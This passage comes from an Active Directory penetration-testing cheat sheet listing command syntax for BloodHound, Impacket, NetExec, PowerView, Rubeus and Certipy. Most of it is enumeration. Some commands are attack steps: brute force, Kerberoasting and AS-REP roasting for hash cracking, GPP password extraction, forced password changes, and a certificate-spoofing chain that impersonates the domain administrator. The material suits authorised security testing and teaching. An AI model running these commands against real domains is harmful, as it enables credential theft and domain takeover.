- nxc wmi /net:<target_ip> /userfile:<userfile_path> /passfile:<passwordfile_path> /bruteforce
```

# Privilege Escalations
```
## Using PowerView.ps1 to normal use of powershell
- uploading via upload, curl, Invoke-WebReQuest
- . ./PowerView.ps1
Get-DomainComputer DC | select name, msds-allowedtoactonbehalfofotheridentity

## Adding a new computer object with PowerMad
- . ./Powermad.ps1

New-MachineAccount -MachineAccount FAKE-COMP01 -Password $(ConvertTo-SecureString 'Password123' -AsPlainText -Force)
- verify if machine was added
Get-ADComputer -identity FAKE-COMP01
```

# Python BloodHound Enumeration
```
bloodhound-python -d pirate.htb -u pentest -p 'p3nt3st2025!&' -ns 10.129.244.95 --dns-tcp --dns-timeout 30 -c All
sudo neo4j console
bloodhound
```

# ============================================================
# BLOODHOUND-PYTHON
# ============================================================

# Display help
bloodhound-python -h

# Collect all supported domain information
bloodhound-python -d "$DOMAIN" \
-u "$USER" -p "$PASS" \
-ns "$DC" -c All

# Collect domain users and groups
bloodhound-python -d "$DOMAIN" \
-u "$USER" -p "$PASS" \
-ns "$DC" -c Group

# Collect domain trusts
bloodhound-python -d "$DOMAIN" \
-u "$USER" -p "$PASS" \
-ns "$DC" -c Trusts

# Collect domain ACL information
bloodhound-python -d "$DOMAIN" \
-u "$USER" -p "$PASS" \
-ns "$DC" -c ACL

# Collect domain object properties
bloodhound-python -d "$DOMAIN" \
-u "$USER" -p "$PASS" \
-ns "$DC" -c ObjectProps

# Collect domain controller information
bloodhound-python -d "$DOMAIN" \
-u "$USER" -p "$PASS" \
-ns "$DC" -c DCOnly

# Specify the output directory
bloodhound-python -d "$DOMAIN" \
-u "$USER" -p "$PASS" \
-ns "$DC" -c All \
--zip

# ============================================================
# BLOODHOUND - LINUX / GUI
# ============================================================

# Start BloodHound Community Edition if installed through Docker
# Follow the official deployment instructions for your installation.
docker compose up -d

# Import the SharpHound ZIP file into BloodHound through its interface.

# Typical analysis queries include:
# - Find Domain Admins
# - Find Kerberoastable users
# - Find AS-REP roastable users
# - Find computers with unconstrained delegation
# - Find users with dangerous ACL permissions
# - Find shortest paths to Domain Admins
# - Find paths from owned accounts to privileged groups
# - Find domain trust relationships

# LDAP, Kerberos, SMB, RPC and AD Enumeration Utilities

# ============================================================
# IMPACKET FAMILY
# ============================================================

# -------------------- GetADUsers.py --------------------

# Enumerate domain users and their information
GetADUsers.py "$DOMAIN/$USER:$PASS" -dc-ip "$DC"

# Enumerate all users, including disabled accounts
GetADUsers.py "$DOMAIN/$USER:$PASS" -all -dc-ip "$DC"

# Enumerate information about a particular user
GetADUsers.py "$DOMAIN/$USER:$PASS" -user administrator -dc-ip "$DC"


# -------------------- GetADComputers.py --------------------

# Enumerate domain computer accounts
GetADComputers.py "$DOMAIN/$USER:$PASS" -dc-ip "$DC"

# Display help and available options
GetADComputers.py -h


# -------------------- GetUserSPNs.py --------------------

# Enumerate accounts with Service Principal Names (SPNs)
# Useful for identifying Kerberoastable service accounts
GetUserSPNs.py "$DOMAIN/$USER:$PASS" -dc-ip "$DC"

# Request TGS tickets for identified SPN accounts
# Output is formatted for offline password-strength auditing
GetUserSPNs.py "$DOMAIN/$USER:$PASS" -dc-host DC01.domain.local -dc-ip "$DC" -request

# Save requested TGS material to a file
GetUserSPNs.py "$DOMAIN/$USER:$PASS" -dc-ip "$DC" -request -outputfile spn_hashes.txt

# Request a ticket associated with a particular user
GetUserSPNs.py "$DOMAIN/$USER:$PASS" -dc-ip "$DC" -request-user svc_sql

# Enumerate SPNs in a trusted target domain
GetUserSPNs.py "$DOMAIN/$USER:$PASS" -dc-ip "$DC" -target-domain child.corp.local


# -------------------- GetNPUsers.py --------------------

# Enumerate accounts that do not require Kerberos preauthentication
GetNPUsers.py "$DOMAIN/$USER:$PASS" -dc-ip "$DC"

# Check a supplied username list for AS-REP roastable accounts
GetNPUsers.py "$DOMAIN/" -usersfile users.txt -no-pass -dc-ip "$DC"

# Request AS-REP material for identified accounts
GetNPUsers.py "$DOMAIN/" -usersfile users.txt -no-pass -dc-ip "$DC" -request

# Save AS-REP material in Hashcat format
GetNPUsers.py "$DOMAIN/" -usersfile users.txt -no-pass -dc-ip "$DC" -request -format hashcat -outputfile asrep_hashes.txt

# Save AS-REP material in John the Ripper format
GetNPUsers.py "$DOMAIN/" -usersfile users.txt -no-pass -dc-ip "$DC" -request -format john -outputfile asrep_john.txt


# -------------------- findDelegation.py --------------------

# Find accounts configured for Kerberos delegation
findDelegation.py "$DOMAIN/$USER:$PASS" -dc-ip "$DC"

# Enumerate delegation configurations using Kerberos authentication
findDelegation.py "$DOMAIN/$USER" -k -no-pass -dc-ip "$DC"


# -------------------- GetUserGroups.py --------------------

# Enumerate the groups associated with a domain user
GetUserGroups.py "$DOMAIN/$USER:$PASS" -dc-ip "$DC"


# -------------------- lookupsid.py --------------------

# Enumerate domain SIDs and discover domain account/group names
lookupsid.py "$DOMAIN/$USER:$PASS"@"$DC"

# Enumerate SID information with increased verbosity
lookupsid.py "$DOMAIN/$USER:$PASS"@"$DC" -debug


# -------------------- samrdump.py --------------------

# Enumerate users, groups and aliases through SAMR
samrdump.py "$DOMAIN/$USER:$PASS"@"$DC"


# -------------------- rpcdump.py --------------------

# Enumerate available RPC services and endpoints
rpcdump.py "$DC"


# -------------------- rpcmap.py --------------------

# Enumerate RPC interfaces and available RPC methods
rpcmap.py ncacn_ip_tcp:"$DC"


# -------------------- Get-GPPPassword.py --------------------

# Audit legacy Group Policy Preferences for exposed passwords
Get-GPPPassword.py "$DOMAIN/$USER:$PASS"@"$DC"


# -------------------- GetLAPSPassword.py --------------------

# Audit authorized access to legacy Microsoft LAPS password attributes
GetLAPSPassword.py "$DOMAIN/$USER:$PASS"@"$DC"

# ============================================================
# IMPACKET AUTHENTICATION OPTIONS
# ============================================================

# Authenticate using an NTLM hash instead of a plaintext password
# Replace LMHASH and NTHASH with authorized test credentials
# General syntax:
# TOOL.py "$DOMAIN/$USER"@"$DC" -hashes LMHASH:NTHASH

# Use Kerberos authentication
# Requires an appropriate Kerberos ticket cache
# General syntax:
# TOOL.py "$DOMAIN/$USER" -k -no-pass -dc-ip "$DC"

# Enable debugging
# General syntax:
# TOOL.py -debug


# ============================================================
# NETEXEC (NXC)
# ============================================================

# -------------------- SMB --------------------

# Check SMB connectivity and authentication
nxc smb "$DC" -u "$USER" -p "$PASS"

# Users Export
nxc smb domain.local -u '$USER' -p '$PASS' --users-export users.txt

# Enumerate SMB shares
nxc smb "$DC" -u "$USER" -p "$PASS" --shares

# Enumerate domain users
nxc smb "$DC" -u "$USER" -p "$PASS" --users

# Enumerate domain groups
nxc smb "$DC" -u "$USER" -p "$PASS" --groups

# Enumerate local users
nxc smb "$DC" -u "$USER" -p "$PASS" --local-users

# Enumerate logged-on users
nxc smb "$DC" -u "$USER" -p "$PASS" --loggedon-users

# Enumerate password policy
nxc smb "$DC" -u "$USER" -p "$PASS" --pass-pol

# Enumerate domain SID
nxc smb "$DC" -u "$USER" -p "$PASS" --get-sid

# Enumerate computers through SMB
nxc smb "$DC" -u "$USER" -p "$PASS" --computers

# To grab GPP passwords from Linux, use nxc SMB to spider SYSVOL:
nxc smb '$DC' -u '$USER' -p '$PASS' --spider   

# Or read the GPP XML directly:
nxc smb '$DC' -u '$USER' -p '$PASS' -M gpp

# Generate host file
nxc smb '$DC' -u '$USER' -p '$PASS' --generate-hosts-file

# Continue on success

nxc smb '$DC' -u '$USER' -p '$PASS' --continue-on-success

# Use modules 
nxc smb '$DC' -u '$USER' -p '$PASS' -L # --options , -M , -o

# Change password of a DIFFERENT user (requires ForceChangePassword or admin)
nxc smb '$DC' -u '$USER' -p '$PASS' -M change-password -o USER=theusertochangepasswd NEWPASS='Password123!'

# Change my OWN password (e.g. STATUS_PASSWORD_MUST_CHANGE)
nxc smb '$DC' -u '$USER' -p '$PASS' -M change-password -o NEWPASS='Password123!'

# Set NT hash instead of plaintext
nxc smb '$DC' -u '$USER' -p '$PASS' -M change-password -o USER=theusertochangepasswd NEWNTHASH=hashvalue   

# -------------------- LDAP --------------------

# Connect and authenticate against LDAP
nxc ldap "$DC" -u "$USER" -p "$PASS"

# Enumerate domain users
nxc ldap "$DC" -u "$USER" -p "$PASS" --users

# Enumerate domain groups
nxc ldap "$DC" -u "$USER" -p "$PASS" --groups

# Enumerate domain computers
nxc ldap "$DC" -u "$USER" -p "$PASS" --computers

# Enumerate password policy
nxc ldap "$DC" -u "$USER" -p "$PASS" --pass-pol

# Enumerate trusted domains
nxc ldap "$DC" -u "$USER" -p "$PASS" --trusted-for-delegation

# Enumerate accounts with unconstrained delegation
nxc ldap "$DC" -u "$USER" -p "$PASS" --trusted-for-delegation

# Enumerate domain functional information
nxc ldap "$DC" -u "$USER" -p "$PASS" --get-sid

# user description because sometimes, passwords are left as notes
nxc ldap domain.local -u '$USER' -p '$PASS' --kdcHost dc01.domain.local -M get-desc-users

# BloodHound Collection with nxc
nxc ldap domain.local -u '$USER' -p '$PASS' --bloodhound -c All --dns-server

# Kerberoasting to crack 
nxc ldap domain.local -u '$USER' -p '$PASS' --kerberoasting krb.txt   

# -------------------- WinRM --------------------

# Check WinRM authentication and connectivity
nxc winrm "$TARGET" -u "$USER" -p "$PASS"


# -------------------- MSSQL --------------------

# Check MSSQL authentication
nxc mssql "$TARGET" -u "$USER" -p "$PASS"


# -------------------- RDP --------------------

# Check RDP authentication
nxc rdp "$TARGET" -u "$USER" -p "$PASS"


# -------------------- General --------------------

# Display available protocols
nxc --help

# Display LDAP module options
nxc ldap -L

# Display SMB module options
nxc smb -L

# ============================================================
# BLOODYAD
# ============================================================

# General connection syntax
bloodyAD --host "$DC" -d "$DOMAIN" -u "$USER" -p "$PASS" COMMAND

# -------------------- DOMAIN ENUMERATION --------------------

# Enumerate general domain information
bloodyAD --host "$DC" -d "$DOMAIN" -u "$USER" -p "$PASS" get domain

# Enumerate domain controllers
bloodyAD --host "$DC" -d "$DOMAIN" -u "$USER" -p "$PASS" get search --filter '(primaryGroupID=516)'

# Enumerate domain users
bloodyAD --host "$DC" -d "$DOMAIN" -u "$USER" -p "$PASS" get search --filter '(objectCategory=person)'

# Enumerate computer accounts
bloodyAD --host "$DC" -d "$DOMAIN" -u "$USER" -p "$PASS" get search --filter '(objectCategory=computer)'


# -------------------- OBJECT ENUMERATION --------------------

# Retrieve all attributes of a user object
bloodyAD --host "$DC" -d "$DOMAIN" -u "$USER" -p "$PASS" get object john

# Retrieve selected attributes of a user
bloodyAD --host "$DC" -d "$DOMAIN" -u "$USER" -p "$PASS" get object john --attr sAMAccountName,memberOf,description

# Retrieve attributes of a computer account
bloodyAD --host "$DC" -d "$DOMAIN" -u "$USER" -p "$PASS" get object DC01$

# Enumerate group membership attributes
bloodyAD --host "$DC" -d "$DOMAIN" -u "$USER" -p "$PASS" get object "Domain Admins" --attr member

# Enumerate a user's group membership
bloodyAD --host "$DC" -d "$DOMAIN" -u "$USER" -p "$PASS" get object john --attr memberOf


# -------------------- PERMISSION AUDITING --------------------

# Enumerate objects that the current account can modify
bloodyAD --host "$DC" -d "$DOMAIN" -u "$USER" -p "$PASS" get writable

# Display help for available commands
bloodyAD --help

# Display available get commands
bloodyAD get --help

Important: BloodyAD also has add, set, and remove operations for modifying AD objects, permissions, memberships and delegation settings. Those are change operations, not read-only enumeration.

# ============================================================
# SHARPHOUND - WINDOWS POWERSHELL
# ============================================================

# Collect basic domain information
SharpHound.exe -c DCOnly

# Collect domain users, groups, computers and relationships
SharpHound.exe -c Default

# Collect all supported collection categories
SharpHound.exe -c All

# Collect sessions
SharpHound.exe -c Session

# Collect local group membership
SharpHound.exe -c LocalGroup

# Collect domain group membership
SharpHound.exe -c Group

# Collect domain trusts
SharpHound.exe -c Trusts

# Collect ACL information
SharpHound.exe -c ACL

# Collect object properties
SharpHound.exe -c ObjectProps

# Collect domain controller information
SharpHound.exe -c DCOnly

# Specify a domain
SharpHound.exe -c All --domain corp.local

# Specify a domain controller
SharpHound.exe -c All --domain corp.local --domaincontroller DC01.corp.local

# Specify an output directory
SharpHound.exe -c All --outputdirectory C:\AD-Results

# Specify a custom output filename
SharpHound.exe -c All --outputprefix Corp-Assessment

# Display help
SharpHound.exe --help


# ============================================================
# POWERVIEW
# ============================================================

PowerView has different forks and versions. Some functions and parameters differ, so verify them with Get-Help FunctionName -Full

# Import PowerView
Import-Module .\PowerView.ps1

# Alternatively, load functions into the current session
. .\PowerView.ps1


# -------------------- DOMAIN INFORMATION --------------------

# Get current domain information
Get-Domain

# Get domain policy information
Get-DomainPolicy

# Get domain controllers
Get-DomainController

# Enumerate domain trusts
Get-DomainTrust

# Enumerate trust relationships across the forest
Get-DomainTrustMapping

# Enumerate forest domains
Get-ForestDomain

# Enumerate organizational units
Get-DomainOU

# Enumerate Group Policy Objects
Get-DomainGPO


# -------------------- USER ENUMERATION --------------------

# Enumerate all domain users
Get-DomainUser

# Enumerate a specific user
Get-DomainUser -Identity administrator

# Retrieve all attributes of a user
Get-DomainUser -Identity administrator -Properties *

# Retrieve selected user attributes
Get-DomainUser -Properties samaccountname,description,lastlogon,pwdlastset

# Enumerate users with non-empty descriptions
Get-DomainUser -Properties samaccountname,description |
Where-Object {$_.description -ne $null}

# Enumerate disabled accounts
Get-DomainUser -UACFilter ACCOUNTDISABLE

# Enumerate accounts with the password-not-required flag
Get-DomainUser -UACFilter PASSWD_NOTREQD

# Enumerate accounts with the password-never-expires flag
Get-DomainUser -UACFilter DONT_EXPIRE_PASSWORD

# Enumerate accounts with AdminCount set
Get-DomainUser -AdminCount

# Enumerate accounts with SPNs
# Useful for identifying potential Kerberoasting exposure
Get-DomainUser -SPN

# Enumerate accounts without Kerberos preauthentication
# Useful for identifying AS-REP roasting exposure
Get-DomainUser -PreauthNotRequired

# Enumerate accounts configured for constrained delegation
Get-DomainUser -TrustedToAuth

# Search for users with SID history
Get-DomainUser -LDAPFilter '(sidHistory=*)'


# -------------------- GROUP ENUMERATION --------------------

# Enumerate all domain groups
Get-DomainGroup

# Enumerate a specific group
Get-DomainGroup -Identity "Domain Admins"

# Enumerate members of Domain Admins
Get-DomainGroupMember -Identity "Domain Admins"

# Enumerate nested group memberships recursively
Get-DomainGroupMember -Identity "Domain Admins" -Recurse

# Enumerate members of Enterprise Admins
Get-DomainGroupMember -Identity "Enterprise Admins"

# Enumerate members of Administrators
Get-DomainGroupMember -Identity "Administrators"


# -------------------- COMPUTER ENUMERATION --------------------

# Enumerate all domain computers
Get-DomainComputer

# Retrieve all computer attributes
Get-DomainComputer -Properties *

# Retrieve computer names and operating systems
Get-DomainComputer -Properties dnshostname,operatingsystem

# Enumerate computers with unconstrained delegation
Get-DomainComputer -Unconstrained

# Enumerate computers configured for constrained delegation
Get-DomainComputer -TrustedToAuth

# Enumerate computers with operating system information
Get-DomainComputer -Properties name,operatingsystem,operatingsystemversion


# -------------------- ACL ENUMERATION --------------------

# Enumerate ACLs on a particular AD object
Get-DomainObjectAcl -Identity "Domain Admins"

# Enumerate ACLs on the domain object
Get-DomainObjectAcl -Identity "$BASE_DN"

# Find interesting domain ACL permissions
Find-InterestingDomainAcl

# Retrieve the owner of an AD object
Get-DomainObjectOwner -Identity "Domain Admins"

# Resolve a SID into a readable account name
ConvertFrom-SID "S-1-5-21-111111111-222222222-333333333-500"

# Enumerate resource-based constrained delegation configurations
Get-DomainObject -LDAPFilter '(msDS-AllowedToActOnBehalfOfOtherIdentity=*)'


# -------------------- SHARE AND SESSION ENUMERATION --------------------

# Find accessible domain shares
Find-DomainShare

# Find shares on a particular computer
Find-DomainShare -ComputerName DC01

# Enumerate sessions on a remote computer
Get-NetSession -ComputerName DC01

# Find computers where the current user has local admin access
Find-LocalAdminAccess

# Enumerate locations where a privileged user may be logged on
# Use only within an authorized scope
Find-DomainUserLocation


# ============================================================
# POWERMAD
# ============================================================

# Import PowerMad
Import-Module .\Powermad.ps1

# Display available PowerMad commands
Get-Command -Module Powermad

# Display help for a specific function
Get-Help Get-MachineAccountAttribute -Full

# Retrieve attributes of an existing machine account
Get-MachineAccountAttribute -MachineAccount "WORKSTATION01"

# Inspect machine account-related attributes
# Useful for auditing machine account configuration

# PowerMad is also known for:
#
# New-MachineAccount
#   Creates a new computer account in Active Directory.
#
# Get-MachineAccountAttribute
#   Reads attributes associated with a computer account.
#
# Set-MachineAccountAttribute
#   Modifies attributes of a computer account.
#
# Remove-MachineAccount
#   Removes a computer account.
#
# The latter three modification-related operations should
# only be used with explicit authorization and a rollback plan.

# ============================================================
# KERBRUTE
# ============================================================

# Display help
kerbrute --help

# Display user enumeration options
kerbrute userenum --help

# -------------------- USER ENUMERATION --------------------

# Enumerate valid domain usernames using a wordlist
kerbrute userenum -d "$DOMAIN" --dc "$DC" users.txt

# Save valid usernames to a file
kerbrute userenum -d "$DOMAIN" --dc "$DC" users.txt -o valid_users.txt

# Enumerate usernames using a specified number of threads
kerbrute userenum -d "$DOMAIN" --dc "$DC" --threads 5 users.txt

# Enumerate users with verbose output
kerbrute userenum -d "$DOMAIN" --dc "$DC" -v users.txt

# -------------------- OTHER FUNCTIONS --------------------

# Display password spraying syntax for authorized audits
kerbrute passwordspray --help

# Display individual user password testing syntax
kerbrute bruteuser --help

# Display version
kerbrute version

Important functions:
Function	Purpose
userenum	Discover valid domain usernames
passwordspray	Audit password policy exposure
bruteuser	Test a specific account against a password list
Username enumeration is generally the best starting point for understanding the domain's account namespace.


# ============================================================
# TARGETEDKERBEROAST
# ============================================================

# Display available options
python3 targetedKerberoast.py -h

# Understand the tool's purpose:
#
# TargetedKerberoast focuses on identifying service-account
# Kerberos exposure, including accounts whose attributes
# may be modifiable by the authenticated assessment user.
#
# It is different from ordinary GetUserSPNs enumeration.
#
# GetUserSPNs:
#   Identifies existing SPNs and requests service tickets.
#
# TargetedKerberoast:
#   Assesses targeted service-account Kerberos exposure.
#
# Important:
#   Review the tool's current README for its exact invocation.
#   Its operations can involve modifying AD attributes.
#   Do not run modification or ticket-request operations
#   against production accounts without explicit approval.

targetedkerberoast.py -d domain.local -u '$USER' -p '$PASS'

# ============================================================
# LDAPSEARCH
# ============================================================

# -------------------- BASIC CONNECTION --------------------

# Anonymous LDAP RootDSE query
ldapsearch -x -H ldap://"$DC" -s base -b "" namingContexts

# Authenticate using a domain account
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN"

# Connect using LDAPS
ldapsearch -x -H ldaps://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN"

# -------------------- DOMAIN ENUMERATION --------------------

# Enumerate all objects in the domain
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" "(objectClass=*)"

# Enumerate domain users
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" "(objectCategory=person)" sAMAccountName

# Enumerate computer accounts
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" "(objectCategory=computer)" \
sAMAccountName dNSHostName operatingSystem

# Enumerate domain groups
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" "(objectCategory=group)" \
cn member

# -------------------- USER FILTERS --------------------

# Find the Administrator account
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" "(sAMAccountName=Administrator)"

# Find users with an SPN
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" \
"(&(objectCategory=person)(servicePrincipalName=*))" \
sAMAccountName servicePrincipalName

# Find users without Kerberos preauthentication
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" \
"(&(objectCategory=person)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" \
sAMAccountName userAccountControl

# Find disabled accounts
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" \
"(&(objectCategory=person)(userAccountControl:1.2.840.113556.1.4.803:=2))" \
sAMAccountName

# Find accounts with passwords that never expire
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" \
"(&(objectCategory=person)(userAccountControl:1.2.840.113556.1.4.803:=65536))" \
sAMAccountName

# Find accounts with descriptions
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" \
"(&(objectCategory=person)(description=*))" \
sAMAccountName description

# Find accounts with SID history
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" "(sIDHistory=*)" \
sAMAccountName sIDHistory

# -------------------- GROUP MEMBERSHIP --------------------

# Enumerate Domain Admins group membership
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" \
"(&(objectCategory=group)(cn=Domain Admins))" \
cn member

# Enumerate Enterprise Admins group membership
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" \
"(&(objectCategory=group)(cn=Enterprise Admins))" \
cn member

# -------------------- OBJECT ATTRIBUTES --------------------

# Retrieve all attributes for a particular user
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" "(sAMAccountName=john)" "*"

# Retrieve user-specific attributes
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" "(sAMAccountName=john)" \
cn mail memberOf description pwdLastSet lastLogon

# Retrieve the domain password policy attributes
ldapsearch -x -H ldap://"$DC" \
-D "$USER@$DOMAIN" -W \
-b "$BASE_DN" -s base \
"(objectClass=*)" \
minPwdLength maxPwdAge minPwdAge lockoutThreshold lockoutDuration

LDAP filter operators worth remembering:
Operator	Meaning
&	AND
\|	OR
!	NOT
*	Wildcard
=	Equality
>=	Greater than or equal
<=	Less than or equal
1.2.840.113556.1.4.803	AD bitwise AND matching rule
1.2.840.113556.1.4.1941	AD matching-rule-in-chain (recursive membership)



# ============================================================
# ACTIVE DIRECTORY POWERSHELL MODULE
# ============================================================

# Import Active Directory module
Import-Module ActiveDirectory

# -------------------- DOMAIN --------------------

# Get domain information
Get-ADDomain

# Get forest information
Get-ADForest

# Get domain controllers
Get-ADDomainController -Filter *

# Get domain password policy
Get-ADDefaultDomainPasswordPolicy

# Get domain trusts
Get-ADTrust -Filter *


# -------------------- USERS --------------------

# Enumerate all users
Get-ADUser -Filter *

# Enumerate a specific user
Get-ADUser -Identity administrator

# Retrieve all user attributes
Get-ADUser -Identity administrator -Properties *

# Enumerate selected attributes
Get-ADUser -Filter * -Properties Description,LastLogonDate,PasswordLastSet

# Find users with SPNs
Get-ADUser -Filter {ServicePrincipalName -like "*"}

# Find disabled users
Get-ADUser -Filter {Enabled -eq $false}

# Find enabled users
Get-ADUser -Filter {Enabled -eq $true}

# Find users whose passwords never expire
Get-ADUser -Filter {PasswordNeverExpires -eq $true}

# Find users with password not required
Get-ADUser -Filter {PasswordNotRequired -eq $true}

# Find users with descriptions
Get-ADUser -Filter * -Properties Description |
Where-Object {$_.Description -ne $null}


# -------------------- GROUPS --------------------

# Enumerate all groups
Get-ADGroup -Filter *

# Enumerate a particular group
Get-ADGroup -Identity "Domain Admins"

# Enumerate direct group members
Get-ADGroupMember -Identity "Domain Admins"

# Enumerate nested group members recursively
Get-ADGroupMember -Identity "Domain Admins" -Recursive

# Find groups a user belongs to
Get-ADPrincipalGroupMembership -Identity john


# -------------------- COMPUTERS --------------------

# Enumerate all computers
Get-ADComputer -Filter *

# Retrieve computer operating systems
Get-ADComputer -Filter * -Properties OperatingSystem

# Find Windows Server computers
Get-ADComputer -Filter 'OperatingSystem -like "*Server*"' `
-Properties OperatingSystem

# Retrieve a specific computer
Get-ADComputer -Identity DC01 -Properties *


# -------------------- ORGANIZATIONAL UNITS --------------------

# Enumerate all OUs
Get-ADOrganizationalUnit -Filter *

# Retrieve a particular OU
Get-ADOrganizationalUnit -Identity "OU=IT,DC=corp,DC=local"


# -------------------- OBJECT SEARCH --------------------

# Search all AD objects
Get-ADObject -Filter *

# Search for objects with SID history
Get-ADObject -Filter {sIDHistory -like "*"}

# Search for objects with SPNs
Get-ADObject -LDAPFilter "(servicePrincipalName=*)"

# ============================================================
# ENUM4LINUX-NG
# ============================================================

# Basic enumeration
enum4linux-ng "$DC"

# Enumerate using domain credentials
enum4linux-ng -u "$USER" -p "$PASS" "$DC"

# Enumerate users
enum4linux-ng -U "$DC"

# Enumerate groups
enum4linux-ng -G "$DC"

# Enumerate shares
enum4linux-ng -S "$DC"

# Enumerate password policy
enum4linux-ng -P "$DC"

# Enumerate operating system information
enum4linux-ng -O "$DC"

# Perform comprehensive enumeration
enum4linux-ng -A "$DC"

# Save output in JSON format
enum4linux-ng -A -oJ ad_results "$DC"

# Display help
enum4linux-ng -h

# ============================================================
# RUBEUS
# ============================================================

Windows-based Kerberos interaction, ticket inspection and AD Kerberos security assessment

# ============================================================
# RUBEUS - QUICK REFERENCE
# ============================================================

# triage
# Lists Kerberos tickets across logon sessions.

# dump
# Extracts Kerberos tickets from logon sessions.

# kerberoast
# Identifies SPN accounts and requests service tickets
# for Kerberoasting assessment.

# asreproast
# Identifies accounts without Kerberos preauthentication
# and requests AS-REP material.

# tgtdeleg
# Retrieves usable Kerberos credential material through
# the Kerberos delegation mechanism.

# asktgt
# Requests a Ticket Granting Ticket using supplied
# credentials or cryptographic key material.

# asktgs
# Requests a service ticket using an existing TGT.

# klist
# Windows native command for viewing cached Kerberos tickets.

# klist purge
# Windows native command for clearing cached Kerberos tickets.

# Display general help
.\Rubeus.exe help

# Display help for a specific command
.\Rubeus.exe help tgtdeleg

# -------------------- KERBEROS TICKETS --------------------

# Display current Kerberos tickets
.\Rubeus.exe triage

# Display detailed information about current logon sessions
.\Rubeus.exe klist

# Display tickets associated with the current logon session
.\Rubeus.exe dump

# Display tickets in a specific logon session
.\Rubeus.exe dump /luid:0x3e7

# -------------------- TGT ENUMERATION --------------------

# Inspect the current Kerberos TGT
.\Rubeus.exe tgtdeleg

# Request a TGT for an authorized test account
.\Rubeus.exe asktgt /user:john /password:Password123

# Request a TGT using an NTLM hash
.\Rubeus.exe asktgt /user:john /rc4:NTHASH

# Request a TGT using an AES256 key
.\Rubeus.exe asktgt /user:john /aes256:AES256KEY

# Request a TGT using an AES128 key
.\Rubeus.exe asktgt /user:john /aes128:AES128KEY

# -------------------- SERVICE TICKETS --------------------

# Request a service ticket for an SPN
.\Rubeus.exe asktgs /ticket:BASE64_TGT /service:cifs/DC01.corp.local

# Inspect service tickets in the current session
.\Rubeus.exe triage

# -------------------- KERBEROASTING --------------------

# Enumerate Kerberoastable accounts
.\Rubeus.exe kerberoast

# Request tickets for accounts with SPNs
.\Rubeus.exe kerberoast /outfile:kerberoast.txt

# Request tickets using a specified domain controller
.\Rubeus.exe kerberoast /dc:DC01.corp.local

# -------------------- AS-REP ROASTING --------------------

# Enumerate accounts without Kerberos preauthentication
.\Rubeus.exe asreproast

# Save AS-REP material to a file
.\Rubeus.exe asreproast /outfile:asrep.txt

# -------------------- DELEGATION ENUMERATION --------------------

# Enumerate delegation-related Kerberos information
.\Rubeus.exe tgtdeleg

# -------------------- TICKET MANAGEMENT --------------------

# Display current tickets
klist

# Purge tickets from the current logon session
# WARNING: This affects the current logon session.
klist purge

# -------------------- GENERAL --------------------

# Display available commands
.\Rubeus.exe help

# Display detailed command documentation
.\Rubeus.exe help kerberoast


# ============================================================
# CERTIPY - ACTIVE DIRECTORY CERTIFICATE SERVICES
# ============================================================

Linux-based Active Directory Certificate Services (AD CS) enumeration, configuration auditing and security assessment

Certipy is particularly useful for identifying certificate template misconfigurations that could allow privilege escalation.

# Display general help
certipy-ad -h

# Display version
certipy-ad -v

# Display help for a particular command
certipy-ad find -h


# -------------------- AD CS ENUMERATION --------------------

# Enumerate Certificate Authorities and certificate templates
certipy-ad find \
-u "$USER@$DOMAIN" -p "$PASS" \
-dc-ip "$DC"

# Enumerate and display results directly in the terminal
certipy-ad find \
-u "$USER@$DOMAIN" -p "$PASS" \
-dc-ip "$DC" -stdout

# Enumerate vulnerable certificate templates
certipy-ad find \
-u "$USER@$DOMAIN" -p "$PASS" \
-dc-ip "$DC" -vulnerable

# Enumerate enabled certificate templates
certipy-ad find \
-u "$USER@$DOMAIN" -p "$PASS" \
-dc-ip "$DC" -enabled

# Enumerate certificate authorities only
certipy-ad find \
-u "$USER@$DOMAIN" -p "$PASS" \
-dc-ip "$DC" -dc-only

# Enumerate and save results in JSON format
certipy-ad find \
-u "$USER@$DOMAIN" -p "$PASS" \
-dc-ip "$DC" -json \
-output adcs_results

# Enumerate and save results in text format
certipy-ad find \
-u "$USER@$DOMAIN" -p "$PASS" \
-dc-ip "$DC" -text \
-output adcs_results

# Enumerate certificate issuance policies
certipy-ad find \
-u "$USER@$DOMAIN" -p "$PASS" \
-dc-ip "$DC" -oids

# 1. Request the spoofed cert (your command)
certipy-ad req -u '$USER' -p '$PASS' -dc-ip '$IP' -target 'dc01.domain.local' -ca 'domain-DC01-CA' -template 'CA_Vuln_Template_Name' -upn 'administrator@domain.local' -sid 'sid-value'

# 2. Authenticate with the cert → get TGT + NTLM hash
certipy-ad auth -pfx administrator.pfx -dc-ip '$IP'

# 3. Use the TGT (exported to KRB5CC_ADMIN) or the NTLM hash for further ops
export KRB5CCNAME=KRB5CC_ADMIN
nxc smb '$DC' -u 'administrator' -k   $ OR certipy-ad auth -pfx 'file.pfx' -dc-ip '$IP'

# -------------------- CERTIFICATE AUTHORITY --------------------

# Display CA command options
certipy-ad ca -h

# Enumerate templates enabled on a particular CA
certipy-ad ca \
